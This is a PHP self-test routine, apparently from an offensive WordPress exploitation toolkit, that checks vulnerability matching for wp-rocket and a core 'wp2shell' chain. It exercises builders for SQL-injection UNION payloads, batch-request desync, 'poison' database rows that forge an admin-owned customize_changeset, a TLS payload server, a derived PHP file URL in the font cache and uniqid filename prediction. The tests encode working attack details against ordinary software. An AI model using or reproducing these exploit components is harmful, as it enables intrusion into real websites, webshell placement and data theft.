    // 10h) wp-rocket: matching versi + beacon data parse + hosted link + font URL + lint server TLS
    $wrHits = array_column(vuln_hits(['wp-rocket' => ['version' => '3.24.1']], null), 'slug');
    $wrSafe = vuln_hits(['wp-rocket' => ['version' => '3.24.2']], null);
    (in_array('wp-rocket', $wrHits) && empty($wrSafe))
        ? ok('vuln: wp-rocket 3.24.1 kena, 3.24.2 tidak (patched)')
        : bad('vuln: wp-rocket matching versi salah');
    $bdHtml = '<script>var rocket_beacon_data = {"ajax_url":"http:\/\/x\/wp-admin\/admin-ajax.php","nonce":"2ff36599b3","url":"http:\/\/x","is_mobile":false,"processed_extensions":["woff2","woff","ttf"]};</script>';
    $bd = wpr_beacon_data($bdHtml);
    $okBd = is_array($bd) && ($bd['nonce'] ?? '') === '2ff36599b3' && ($bd['url'] ?? '') === 'http://x'
        && ($bd['processed_extensions'][0] ?? '') === 'woff2'
        && wpr_beacon_data('<html>gak ada beacon</html>') === null;
    $okBd ? ok('wpr_beacon_data OK (nonce+url+processed_extensions; tanpa beacon -> null)')
        : bad('wpr_beacon_data: ' . json_encode($bd));
    $wrHref = 'http://x/wp-content/cache/fonts/1/google-fonts/css/0/d/f/8f4c77e94ce289ff102778c699db9.css';
    $linkHtml = '<link crossorigin data-wpr-hosted-gf-parameters="x=//fonts.googleapis.com/css2?family=Pwn.woff2" href="' . $wrHref . '" rel="preload">';
    $okWrLink = wpr_parse_hosted_link($linkHtml) === $wrHref
        && wpr_font_url_from_css($wrHref, 'bbhx.php') === 'http://x/wp-content/cache/fonts/1/google-fonts/fonts/bbhx.php';
    $okWrLink ? ok('wpr hosted-link + font URL derivasi OK') : bad('wpr link/font url: ' . wpr_parse_hosted_link($linkHtml));
    $wrSrv = wpr_server_script('/tmp/c.pem', '/tmp/k.pem', 'payload.test', 8443);
    $o5 = []; $rc5 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($wrSrv) . ' 2>&1', $o5, $rc5);
    $rc5 === 0 ? ok('wpr payload server TLS lint OK') : bad('wpr server lint: ' . implode("\n", $o5));
    @unlink($wrSrv);
    // 10i) wp2shell (core): matching versi + payload builder + poison graph + parser
    $w2sHit = array_column(vuln_hits([], '7.0.1'), 'cve');
    $w2sSafe = vuln_hits([], '7.0.2');
    $w2sSql = array_column(vuln_hits([], '6.8.5'), 'cve');
    $okW2sVer = w2s_version_affected('6.9.4') && !w2s_version_affected('6.9.5')
        && w2s_version_affected('7.0.1') && !w2s_version_affected('7.0.2')
        && !w2s_version_affected('6.8.5') && !w2s_version_affected('7.2')
        && in_array('CVE-2026-63030 + CVE-2026-60137', $w2sHit, true)
        && empty($w2sSafe) && in_array('CVE-2026-60137', $w2sSql, true)
        && count($w2sSql) === 1;
    $okW2sVer ? ok('vuln: core wp2shell 6.9.0-6.9.4/7.0.0-7.0.1 kena, 6.9.5/7.0.2/7.2 aman, 6.8.x SQLi doang')
        : bad('wp2shell versi: ' . json_encode([$w2sHit, $w2sSafe, $w2sSql]));
    $w2sRow = w2s_sql_post_row('1', ['content' => 'AB', 'title' => 't', 'status' => 'draft', 'post_type' => 'page']);
    $w2sCols = explode(',', substr($w2sRow, 7));
    $w2sPl = w2s_union_payload('0) AND 1=0-- x');
    $w2sInner = $w2sPl['requests'][1]['body']['requests'] ?? [];
    $w2sPl2 = w2s_union_payload('x', [['method' => 'POST', 'path' => '/wp/v2/users', 'body' => ['username' => 'u']]]);
    $w2sInner2 = $w2sPl2['requests'][1]['body']['requests'] ?? [];
    $okW2sPayload = w2s_uri_encode("a b/c\n") === 'a%20b%2Fc%0A'
        && count($w2sCols) === 23 && has($w2sRow, '0x4142') && has($w2sRow, '0x74') && has($w2sRow, '0x6472616674') && has($w2sRow, '0x70616765')
        && ($w2sPl['requests'][0]['path'] ?? '') === '///'
        && count($w2sInner) === 4
        && starts_with($w2sInner[1]['path'] ?? '', '/wp/v2/widgets?author_exclude=0%29%20AND%201%3D0--%20x&per_page=500&orderby=none')
        && count($w2sInner2) === 6 && ($w2sInner2[4]['path'] ?? '') === '/wp/v2/users'
        && has(json_encode($w2sPl2), '"body":{}')
        && w2s_oembed_cache_key('http://x/?p=1#tok0') === md5('http://x/?p=1#tok0' . W2S_EMBED_ATTRS)
        && w2s_embed_shortcode('http://x/?p=1') === '[embed width="500" height="750"]http://x/?p=1[/embed]';
    $okW2sPayload ? ok('w2s payload builders OK (uri_encode, row 23 kolom hex, outer+inner batch desync, oembed key/embed)')
        : bad('w2s payload builders: ' . json_encode([count($w2sCols), $w2sInner[1] ?? null, count($w2sInner2)]));
    $w2sG = ['changeset_id' => 101, 'oembed_id' => 102, 'navitem_id' => 103, 'reentry_id' => 104, 'outer_id' => 1800000001, 'inner_id' => 1800000002, 'admin_id' => 7];
    $w2sCs = w2s_build_changeset(103, 1800000002, 7);
    $w2sRows = w2s_build_poison_rows($w2sG, $w2sCs, 'http://x/?p=1');
    $w2sCsj = json_decode($w2sCs, true);
    $okW2sRows = substr_count($w2sRows, 'SELECT ') === 7 && substr_count($w2sRows, ' UNION ALL ') === 6
        && has($w2sRows, '@_wp2s:=IFNULL(@_wp2s,0)+1)=1,102') && has($w2sRows, '0x637573746f6d697a655f6368616e6765736574') // customize_changeset
        && has($w2sRows, '0x7061727365') && has($w2sRows, '0x72657175657374') // parse, request
        && ($w2sCsj['nav_menu_item[103]']['user_id'] ?? 0) === 7
        && ($w2sCsj['nav_menu_item[103]']['value']['object_id'] ?? 0) === 1800000002
        && has($w2sCs, 'nav_menu_item[103]');
    $okW2sRows ? ok('w2s poison graph OK (7 row UNION ALL, changeset user_id admin, loop outer/inner, status parse+type request)')
        : bad('w2s poison rows: ' . json_encode([substr_count($w2sRows, 'SELECT '), $w2sCsj]));
    $w2sMarker = 'deadbeefcafebabe';
    $w2sFakeRes = ['body' => '{"responses":[{"status":400},{"status":200,"body":{"responses":[{"status":201,"body":{"id":9}},{"status":200}]}}]}'];
    $w2sFakeScalar = ['body' => '{"responses":[{"body":{"rendered":"' . $w2sMarker . bin2hex('wp_users') . '"}}]}'];
    $w2sNested = w2s_nested_responses($w2sFakeRes);
    $okW2sParse = w2s_decode_union($w2sFakeScalar, $w2sMarker) === 'wp_users'
        && w2s_decode_union(['body' => 'no marker'], $w2sMarker) === null
        && is_array($w2sNested) && ($w2sNested[0]['status'] ?? 0) === 201
        && w2s_batch_ok(['body' => '{"responses":[]}']) === true
        && w2s_batch_ok(['body' => '<html>404</html>']) === false;
    $okW2sParse ? ok('w2s parser OK (decode_union marker+hex, nested batch responses[1].body.responses, batch_ok)')
        : bad('w2s parser: ' . json_encode([$w2sNested, w2s_decode_union($w2sFakeScalar, $w2sMarker)]));
    // 11) timing -> nama file (uniqid 13 hex)
    $us = 1798533032530000;
    $hex = pe_us_hex($us);
    (preg_match('/^[0-9a-f]{13}$/', $hex) && pe_hex_us($hex) === $us) ? ok('pe_us_hex/pe_hex_us OK (' . $hex . ')') : bad('timing <-> hex: ' . $hex);
    head('SELFTEST SELESAI');
}


